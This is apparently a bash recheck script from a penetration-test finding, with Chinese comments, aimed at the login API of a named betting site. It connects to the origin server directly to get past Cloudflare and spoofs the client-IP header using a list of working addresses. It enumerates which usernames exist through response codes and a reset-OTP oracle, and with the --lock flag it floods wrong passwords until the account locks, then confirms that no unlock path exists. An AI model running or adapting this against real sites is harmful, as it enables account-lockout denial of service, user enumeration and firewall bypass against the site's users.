#!/usr/bin/env bash
# Nova88 登录口锁定 DoS + 存在性 oracle —— 复核封装（第二轮复核脚本，finding#103）
# 用法: ./nova88_lockout_recheck.sh <userName> [--lock]
#   --lock  会对该账号真打到 1102（业务中断，仅限授权的一次性账号！）
# 前置: 源站直连 + 干净 CF-Connecting-IP；userpwd 为 base64(错误口令)
set -u
T="https://www.nova88101.net"
SRC="${SRC:-54.151.213.139}"        # 源站 IP（会变，先 getent/dig 确认）
CFIP="${CFIP:-203.0.113.7}"         # 可用: 203.0.113.7 1.0.0.1 118.189.1.1 103.164.55.81 36.86.63.1
PW=$(printf '%s' "${PW_PLAIN:-NotARealPwd1}" | base64)
U="${1:?usage: $0 <userName> [--lock]}"
MODE="${2:-}"

post() { # $1=path $2=json
  curl -sk --resolve www.nova88101.net:443:${SRC} \
       -H "CF-Connecting-IP: ${CFIP}" \
       -H 'Content-Type: application/json' \
       -X POST --data "$2" "${T}$1"
}

echo "== [0] 对照: 8 位随机串应返回 1101 =="
post /api/Site/SignInV2 "{\"userName\":\"k7v2m9x4\",\"userpwd\":\"${PW}\"}"; echo

echo "== [1] 目标账号 SignInV2（1104=存在并回显 loginErrorCount / 1102=已锁） =="
post /api/Site/SignInV2 "{\"userName\":\"${U}\",\"userpwd\":\"${PW}\"}"; echo

if [ "${MODE}" = "--lock" ]; then
  echo "== [2] 打锁（第 3 次左右到 1102；全程应无 429） =="
  for i in 1 2 3 4 5 6; do
    printf '#%s ' "$i"; post /api/Site/SignInV2 "{\"userName\":\"${U}\",\"userpwd\":\"${PW}\"}"; echo
  done
  echo "== [3] 跨端点 + 跨 IP 持久性 =="
  post /api/Site/AppLoginV2 "{\"userName\":\"${U}\",\"userpwd\":\"${PW}\"}"; echo
  CFIP=182.253.1.1 post /api/Site/SignInV2 "{\"userName\":\"${U}\",\"userpwd\":\"${PW}\"}"; echo
fi

echo "== [4] 无匿名解锁路径（应为 401/114、404、1107、1147） =="
post /api/AccountStrict/SendOTPSMS "{\"userName\":\"${U}\"}"; echo
for p in /api/Site/UnlockAccount /api/Site/ReSetPwdV2 /api/Site/SendResetPwdOTP \
         /api/Site/ReSetPwdByOTP /api/Site/CheckResetPwdToken; do
  printf '%s -> ' "$p"; post "$p" "{\"userName\":\"${U}\"}"; echo
done

echo "== [5] 不耗计数的存在性 oracle（1109=存在 / 9000=不存在），锁定后仍可用 =="
for u in "${U}" k7v2m9x4; do
  printf '%-16s ' "$u"
  post /api/Site/ReSetPwdVerifyOTPV2 "{\"userName\":\"${u}\",\"newPassword\":\"${PW}\",\"otpCode\":\"000000\"}"; echo
done